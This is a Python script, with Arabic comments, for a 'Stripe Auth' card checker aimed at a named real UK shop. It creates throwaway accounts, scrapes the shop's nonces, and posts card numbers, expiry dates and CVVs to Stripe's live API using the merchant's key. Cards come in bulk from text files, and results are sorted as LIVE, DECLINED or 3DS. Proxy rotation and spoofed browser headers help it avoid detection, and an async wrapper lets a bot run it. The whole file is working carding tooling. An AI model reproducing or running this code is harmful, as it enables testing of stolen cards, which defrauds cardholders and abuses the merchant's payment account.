"""
stripe_auth.py — نسخة أصلية 100% من كود Stripe Auth (cucciobeauty.co.uk).
تحتوي: colorama, Spinner, Counter, validate_proxy, request_with_retry, donate.
مضافة فقط: class StripeAuth (غلاف async) + parse_card + mask.
"""
import os, time, requests, random, uuid
import secrets
import re
import sys
import threading
import io
import contextlib
import asyncio
from datetime import datetime
from colorama import Fore, Style, init
from urllib.parse import quote, unquote, urlencode

try:
    import pyfiglet
except ImportError:
    pyfiglet = None

PROXY_TARGET = "https://sakukshop.com/"
PROXY_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36"
)
PROXY_SCHEMES = ("http", "https", "socks4", "socks4a", "socks5", "socks5h")
GATEWAY_NAME = "Stripe Auth"
ANSI = re.compile(r"\x1b\[[0-9;]*m")


def _supports(char):
    encoding = getattr(sys.stdout, "encoding", None) or "ascii"
    try:
        char.encode(encoding)
        return True
    except (UnicodeEncodeError, LookupError):
        return False


def _symbol(char, fallback):
    return char if _supports(char) else fallback


TICK = _symbol("✔", "[+]")
CROSS = _symbol("✖", "[-]")
PROMPT = _symbol("▹", ">")
BRACKET = _symbol("↳", "[")


class Spinner:
    BRAILLE = ("⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏")
    DOTS = (".", "..", "...", "....", "...", "..")

    def __init__(self, text, duration=4.0, fps=8):
        self.text = text
        self.duration = duration
        self.fps = max(1, fps)
        self.frames = self._build_frames()
        self._stop = threading.Event()
        self._thread = None

    def _build_frames(self):
        base = self.DOTS
        steps = max(1, int(round(self.duration * self.fps)))
        return [base[i % len(base)] for i in range(steps)]

    def _line(self, frame):
        return f"{BRACKET} {self.text} {frame}"

    def _spin(self):
        frame_index = 0
        delay = 1 / self.fps
        sys.stdout.write("\n")
        sys.stdout.flush()
        while not self._stop.is_set():
            frame = self.frames[frame_index % len(self.frames)]
            sys.stdout.write(
                "\033[s"
                "\033[1A"
                "\r" + self._line(frame)
                + "\033[K"
                "\033[u"
            )
            sys.stdout.flush()
            frame_index += 1
            self._stop.wait(delay)

    def _halt(self):
        self._stop.set()
        if self._thread is not None:
            self._thread.join()
            self._thread = None
        sys.stdout.write("\033[1B\r")
        sys.stdout.flush()

    def replace(self, line):
        self._halt()
        sys.stdout.write("\r" + line + "\033[K\n")
        sys.stdout.flush()

    def __enter__(self):
        if not sys.stdout.isatty():
            print(f"{BRACKET} {self.text}")
            return self
        self._thread = threading.Thread(target=self._spin, daemon=True)
        self._thread.start()
        return self

    def __exit__(self, *_):
        self._halt()
        return False


class Counter:
    def __init__(self):
        self.live = 0
        self.declined = 0
        self.three_ds = 0
        self._width = 0

    def update(self, result):
        if result == "live":
            self.live += 1
        elif result == "declined":
            self.declined += 1
        elif result == "3ds":
            self.three_ds += 1
        return self

    def text(self):
        return (
            f"{Fore.LIGHTGREEN_EX}LIVE: {Fore.LIGHTWHITE_EX}{self.live}{Style.RESET_ALL}"
            f"{Fore.LIGHTBLACK_EX}  |  {Style.RESET_ALL}"
            f"{Fore.LIGHTRED_EX}DECLINED: {Fore.LIGHTWHITE_EX}{self.declined}{Style.RESET_ALL}"
            f"{Fore.LIGHTBLACK_EX}  |  {Style.RESET_ALL}"
            f"{Fore.YELLOW}THREE3DS: {Fore.LIGHTWHITE_EX}{self.three_ds}{Style.RESET_ALL}"
        )

    def render(self):
        line = self.text()
        visible = len(ANSI.sub("", line))
        sys.stdout.write("\r" + line + " " * max(0, self._width - visible))
        sys.stdout.flush()
        self._width = visible

    def clear(self):
        if not self._width:
            return
        sys.stdout.write("\r" + " " * self._width + "\r")
        sys.stdout.flush()
        self._width = 0


COUNTER = Counter()
init(autoreset=True)

Browser = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.5 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.4 Safari/605.1.15",
]


def load_cards(filename):
    if not filename.lower().endswith(".txt"):
        raise ValueError("File must have .txt extension")
    cards = []
    try:
        with open(filename, "r", encoding="utf-8") as file:
            for line in file:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split("|")
                if len(parts) != 4:
                    continue
                cc, mm_raw, yy_raw, cvv = (part.strip() for part in parts)
                if not cc.isdigit():
                    continue
                if not mm_raw.isdigit() or not yy_raw.isdigit():
                    continue
                if not cvv.isdigit() or len(cvv) not in (3, 4):
                    continue
                mm = mm_raw.zfill(2)
                yy = yy_raw[-2:] if len(yy_raw) == 4 else yy_raw.zfill(2)
                if not 1 <= int(mm) <= 12:
                    continue
                cards.append({"cc": cc, "mm": mm, "yy": yy, "cvv": cvv})
    except OSError as exc:
        raise OSError(f"Failed to read file: {exc}") from exc
    return cards


def gstr(source, start, end):
    try:
        return source.split(start, 1)[1].split(end, 1)[0]
    except IndexError:
        return ""


def parse_proxy_string(raw):
    text = (raw or "").strip().strip("'\"")
    if not text:
        return None
    scheme = None
    if "://" in text:
        scheme, text = text.split("://", 1)
        scheme = scheme.strip().lower()
        if scheme not in PROXY_SCHEMES:
            raise ValueError(f"unsupported proxy scheme: {scheme}")
    username = password = None
    if "@" in text:
        creds, text = text.rsplit("@", 1)
        if ":" in creds:
            username, password = creds.split(":", 1)
        else:
            username, password = creds, ""
        host, _, port = text.rpartition(":")
        if not host:
            host, port = text, None
    else:
        parts = text.split(":")
        if len(parts) >= 4:
            host, port = parts[0], parts[1]
            username = parts[2]
            password = ":".join(parts[3:])
        elif len(parts) == 3:
            host, port = parts[0], parts[1]
            username, password = parts[2], ""
        else:
            host = parts[0]
            port = parts[1] if len(parts) == 2 else None
    host = host.strip().strip("[]")
    if not host:
        raise ValueError("proxy host missing")
    try:
        port = int(port) if port is not None else None
    except (TypeError, ValueError):
        raise ValueError(f"bad proxy port: {port!r}")
    if port is not None and not 0 < port < 65536:
        raise ValueError(f"proxy port out of range: {port}")
    if username is not None:
        username = unquote(username)
        password = unquote(password) if password is not None else ""
    scheme = scheme or "http"
    has_auth = bool(username)
    auth = f"{quote(username, safe='')}:{quote(password or '', safe='')}@" if has_auth else ""
    url = f"{scheme}://{auth}{host}"
    if port is not None:
        url += f":{port}"
    return {"scheme": scheme, "host": host, "port": port,
            "username": username, "password": password,
            "has_auth": has_auth, "url": url, "raw": text}


def proxy_dict(parsed):
    return {"http": parsed["url"], "https": parsed["url"]}


def check_proxy_against(parsed, target=PROXY_TARGET, timeout=30):
    proxies = proxy_dict(parsed)
    try:
        resp = requests.get(
            target, proxies=proxies, timeout=timeout,
            headers={"user-agent": PROXY_UA, "accept": "text/html,*/*"},
            allow_redirects=True,
        )
        status = resp.status_code
        error = None
        error_type = None
    except Exception as exc:
        status = None
        error = f"{type(exc).__name__}: {exc}"
        error_type = type(exc).__name__
    return {"ok": status == 200, "status": status, "error": error, "error_type": error_type}


def validate_proxy(proxy, target=PROXY_TARGET):
    if not proxy:
        print(f"{Fore.LIGHTRED_EX}{BRACKET} Without proxy {CROSS}{Style.RESET_ALL}")
        return None
    try:
        parsed = parse_proxy_string(proxy)
    except ValueError as exc:
        print(
            f"{Fore.LIGHTRED_EX}{BRACKET} Proxy die {CROSS}{Style.RESET_ALL}"
            f"   |  parse failed: {exc}"
        )
        return None
    if not parsed:
        return None
    endpoint = f"{parsed['scheme']}://{parsed['host']}:{parsed['port']}"
    with Spinner("Validate proxy") as spin:
        probe = check_proxy_against(parsed, target)
        if probe["ok"]:
            spin.replace(
                f"{Fore.LIGHTGREEN_EX}{BRACKET} Proxy live {TICK}{Style.RESET_ALL}"
                f"   |  {endpoint}  |  HTTP {probe['status']}"
            )
            return parsed
        if probe["status"] is not None:
            spin.replace(
                f"{Fore.LIGHTRED_EX}{BRACKET} Proxy die {CROSS}{Style.RESET_ALL}"
                f"   |  {endpoint}  |  HTTP {probe['status']}"
            )
        else:
            reason = probe.get("error_type") or "no response"
            spin.replace(
                f"{Fore.LIGHTRED_EX}{BRACKET} Proxy die {CROSS}{Style.RESET_ALL}"
                f"   |  {endpoint}  |  {reason}"
            )
    return None


def print_banner():
    if pyfiglet is not None:
        try:
            art = pyfiglet.figlet_format("CHKA", font="slant")
        except Exception:
            art = pyfiglet.figlet_format("CHKA")
        print(f"{Fore.CYAN}{art}{Style.RESET_ALL}")
    else:
        print(f"{Fore.CYAN}{'CHKA'}{Style.RESET_ALL}")
    rule = "-" * 62
    print(f"{Fore.LIGHTBLACK_EX}{rule}{Style.RESET_ALL}")
    print(
        f"{Fore.CYAN}  Stripe checker auth{Style.RESET_ALL}"
        f"{Fore.LIGHTBLACK_EX}  |  Proxy/Proxyless support.{Style.RESET_ALL}"
    )
    print(f"{Fore.LIGHTBLACK_EX}{rule}{Style.RESET_ALL}")


RETRY_ATTEMPTS = 3
RETRY_BACKOFF = 1.5


def request_with_retry(session, method, url, **kwargs):
    attempts = max(1, RETRY_ATTEMPTS)
    attempt = 0
    while True:
        try:
            return session.request(method, url, **kwargs)
        except requests.RequestException:
            if attempt >= attempts - 1:
                raise
            time.sleep(RETRY_BACKOFF ** attempt)
            attempt += 1


def donate(card, proxy=None):
    """
    نفس donate() الأصلي حرفياً.
    ترجع dict بدل الطباعة فقط (للبوت).
    """
    cc = card.get('cc')
    mm = card.get('mm')
    yy = card.get('yy')
    cvv = card.get('cvv')
    email = f"{secrets.token_hex(3)}{int(time.time()*1000)%100000}@{random.choice(['gmail.com','yahoo.com','outlook.com','proton.me','icloud.com', 'hotmail.com', 'mailgun.co', 'momoi.re','protonmail.com','yandex.com'])}"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    brwser = random.choice(Browser)
    ss = requests.Session()
    if proxy:
        parsed = validate_proxy(proxy)
        if parsed:
            endpoint = f"{parsed['scheme']}://{parsed['host']}:{parsed['port']}"
            ss.proxies.update(proxy_dict(parsed))
            print(
                f"{Fore.LIGHTGREEN_EX}{BRACKET} Proxy live {TICK}{Style.RESET_ALL}"
                f"   |  {endpoint}"
            )
        else:
            print(
                f"{Fore.LIGHTRED_EX}{BRACKET} Proxy die {CROSS}{Style.RESET_ALL}"
                f"   |  request will run direct"
            )

    kind = "declined"
    verdicts = [f"{Fore.LIGHTRED_EX}unknown{Style.RESET_ALL}"]
    result = {"status": "ERROR", "card": f"{cc[:4]}****{cc[-4:]}",
              "message": "", "order": None, "proxy": proxy or "direct"}

    def report():
        COUNTER.clear()
        print(
            f"{Fore.LIGHTWHITE_EX}{cc}|{mm}|{yy}|{cvv}{Style.RESET_ALL} ---> "
            + "  ".join(verdicts)
        )
        COUNTER.update(kind)
        COUNTER.render()

    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        'cache-control': 'no-cache',
        'dnt': '1',
        'pragma': 'no-cache',
        'priority': 'u=0, i',
        'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'none',
        'sec-fetch-user': '?1',
        'upgrade-insecure-requests': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
    }

    try:
        response = ss.get('https://cucciobeauty.co.uk/my-account/', headers=headers, timeout=30, verify=False)
        regnonce = gstr(response.text, 'name="woocommerce-register-nonce" value="', '"')
        if not regnonce:
            result["message"] = "فشل جلب nonce التسجيل"
            return result

        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9,id;q=0.8',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'dnt': '1',
            'origin': 'https://cucciobeauty.co.uk',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://cucciobeauty.co.uk/my-account/',
            'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
        }

        data = {
            'email': email,
            'mailchimp_woocommerce_newsletter': '1',
            'wc_order_attribution_source_type': 'organic',
            'wc_order_attribution_referrer': 'https://www.google.com/',
            'wc_order_attribution_session_entry': 'https://cucciobeauty.co.uk/privacy-policy/',
            'wc_order_attribution_session_start_time': timestamp,
            'wc_order_attribution_session_pages': '1',
            'wc_order_attribution_session_count': '2',
            'wc_order_attribution_user_agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            'woocommerce-register-nonce': regnonce,
            '_wp_http_referer': '/my-account/',
            'register': 'Register',
        }

        ss.post('https://cucciobeauty.co.uk/my-account/', headers=headers, data=data, timeout=30, verify=False)

        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9,id;q=0.8',
            'cache-control': 'no-cache',
            'dnt': '1',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://cucciobeauty.co.uk/my-account/',
            'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
        }

        ss.get('https://cucciobeauty.co.uk/my-account/payment-methods/', headers=headers, timeout=30, verify=False)

        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9,id;q=0.8',
            'cache-control': 'no-cache',
            'dnt': '1',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://cucciobeauty.co.uk/my-account/payment-methods/',
            'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
        }

        response = ss.get('https://cucciobeauty.co.uk/my-account/add-payment-method/', headers=headers, timeout=30, verify=False)
        create_payment_intent = gstr(response.text, 'createAndConfirmSetupIntentNonce":"', '"')
        if not create_payment_intent:
            result["message"] = "فشل جلب nonce الدفع"
            return result

        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9,id;q=0.8',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'dnt': '1',
            'origin': 'https://js.stripe.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
        }

        data = f'type=card&card[number]={cc}&card[cvc]={cvv}&card[exp_year]={yy}&card[exp_month]={mm}&allow_redisplay=unspecified&billing_details[address][country]=GB&pasted_fields=number%2Ccvc&payment_user_agent=stripe.js%2F39f8e4a117%3B+stripe-js-v3%2F39f8e4a117%3B+payment-element%3B+deferred-intent&referrer=https%3A%2F%2Fcucciobeauty.co.uk&time_on_page=15200&client_attribution_metadata[client_session_id]=05cfea9e-fd00-4feb-81e5-808e723bf241&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=payment-element&client_attribution_metadata[merchant_integration_version]=2021&client_attribution_metadata[payment_intent_creation_flow]=deferred&client_attribution_metadata[payment_method_selection_flow]=merchant_specified&client_attribution_metadata[elements_session_id]=elements_session_10gUmYHFmvp&client_attribution_metadata[elements_session_config_id]=c83a5d61-5a91-4294-bdb3-432b3c5144b7&client_attribution_metadata[merchant_integration_additional_elements][0]=payment&guid=25803b5e-49c6-4f90-8ed0-b48a5833f25675ce6b&muid=087f5cf7-7ca2-4ae9-a69e-ad53177349a6cfcdaa&sid=c779ac6a-f31d-4a24-a703-9eed390920dfcea38c&key=pk_live_51JEunOFB9sxchd5wgpRZnP6VAcniiIT3GWrIFzvKSFRDhg8i8Y02LWk7DpmumzYLOfX5sv7yQJllm3Ir7pqSCBNq00eOAzeWWn&_stripe_version=2025-09-30.clover'

        response = ss.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=30, verify=False)
        idpm = gstr(response.text, '"id": "', '"')
        if not idpm:
            message = gstr(response.text, '"message": "', '"')
            kind = "declined"
            verdicts = [f"{Fore.LIGHTRED_EX}{message}{Style.RESET_ALL}"]
            report()
            result["status"] = "DECLINED"
            result["message"] = message or "مرفوضة"
            return result

        headers = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9,id;q=0.8',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'dnt': '1',
            'origin': 'https://cucciobeauty.co.uk',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://cucciobeauty.co.uk/my-account/add-payment-method/',
            'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }

        data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': idpm,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': create_payment_intent,
        }

        response = ss.post('https://cucciobeauty.co.uk/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=30, verify=False)
        res = response.json()
        status = gstr(response.text, '"status":"', '"')
        message1 = gstr(response.text, '"message":"', '"')

        if status == "succeeded":
            kind = "live"
            verdicts = [f"{Fore.LIGHTGREEN_EX}{status}{Style.RESET_ALL}"]
            result["status"] = "CHARGED"
            result["message"] = "SetupIntent succeeded"

        elif message1:
            kind = "declined"
            verdicts = [f"{Fore.LIGHTRED_EX}{message1}{Style.RESET_ALL}"]
            result["status"] = "DECLINED"
            result["message"] = message1

        data = res.get("data", {}) if isinstance(res, dict) else {}
        status = data.get("status") if isinstance(data, dict) else None
        seti_id = data.get("id") if isinstance(data, dict) else None

        if status == "requires_action":
            result["status"] = "3DS"
            result["message"] = "تحتاج تحقق 3D Secure"
            kind = "3ds"
            verdicts = [f"{Fore.YELLOW}{status}{Style.RESET_ALL}"]

        if seti_id:
            result["order"] = seti_id

        COUNTER.clear()
        print(
            f"{Fore.LIGHTWHITE_EX}{cc}|{mm}|{yy}|{cvv}{Style.RESET_ALL} ---> "
            + "  ".join(verdicts)
        )
        COUNTER.update(kind)
        COUNTER.render()

        return result

    except requests.Timeout:
        result["message"] = "مهلة"
        return result
    except requests.ConnectionError:
        result["message"] = "فشل الاتصال"
        return result
    except Exception as e:
        result["message"] = f"{type(e).__name__}: {str(e)[:80]}"
        return result


# ═══════════════════════════════════════════════════════════════
# غلاف للبوت (StripeAuth) — لا يغيّر donate
# ═══════════════════════════════════════════════════════════════

def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع dict {cc, mm, yy, cvv} أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


class StripeAuth:
    """غلاف async حول donate الأصلي — يلتقط stdout."""

    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        """async wrapper — ينفذ الفحص في thread مع timeout صارم."""
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._run, cc, mm, yy, cvv, proxy, log),
                timeout=150.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (150s)",
                "price": None,
                "order": None,
                "elapsed": 150,
                "proxy": proxy or "direct",
                "site": "cucciobeauty.co.uk",
            }

    def _run(self, cc, mm, yy, cvv, proxy, log):
        card = {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}
        buf = io.StringIO()
        t0 = time.time()
        try:
            with contextlib.redirect_stdout(buf):
                result = donate(card, proxy)
        except Exception as e:
            result = {"status": "ERROR", "card": mask(cc),
                      "message": f"{type(e).__name__}", "order": None,
                      "proxy": proxy or "direct"}

        output = buf.getvalue()
        if log and output:
            for line in output.splitlines()[-5:]:
                try:
                    log(line.strip())
                except Exception:
                    pass

        result["elapsed"] = int(time.time() - t0)
        result.setdefault("price", None)
        result.setdefault("site", "cucciobeauty.co.uk")
        result.setdefault("proxy", proxy or "direct")
        result.setdefault("card", mask(cc))
        return result


# ═══════════════════════════════════════════════════════════════
# CLI الأصلي (يعمل كما هو عند تشغيل الملف مباشرة)
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    os.system("cls" if os.name == "nt" else "clear")
    print_banner()
    raw = input(f"{Fore.CYAN}{PROMPT} Enter card:{Style.RESET_ALL} ").strip().strip("'\"")
    proxy = input(f"{Fore.CYAN}{PROMPT} Enter proxy:{Style.RESET_ALL} ").strip().strip("'\"")
    validate_proxy(proxy)
    card = None
    cards = None
    if raw:
        if raw.endswith('.txt') and os.path.isfile(raw):
            cards = load_cards(raw)
        else:
            parts = raw.split('|')
            if len(parts) not in (3, 4):
                print(
                    f"{Fore.LIGHTRED_EX}{PROMPT} Invalid card format."
                    f" Expected cc|mm|yy|cvv{Style.RESET_ALL}"
                )
                raise SystemExit(1)
            cc = parts[0].strip()
            mm = parts[1].strip().zfill(2)
            yy = parts[2].strip()[2:] if len(parts[2].strip()) == 4 else parts[2].strip().zfill(2)
            cvv = parts[3].strip() if len(parts) == 4 else ''
            card = {'cc': cc, 'mm': mm, 'yy': yy, 'cvv': cvv}
    print(
        f"{Fore.LIGHTCYAN_EX}{PROMPT} Gateway{Style.RESET_ALL}"
        f"{Fore.LIGHTBLACK_EX} : {Style.RESET_ALL}"
        f"{Fore.LIGHTWHITE_EX}{GATEWAY_NAME}{Style.RESET_ALL}"
    )
    print(f"{Fore.LIGHTBLACK_EX}{'-' * 63}{Style.RESET_ALL}")
    COUNTER.render()
    if cards:
        for item in cards:
            donate(item)
    elif card:
        donate(card)
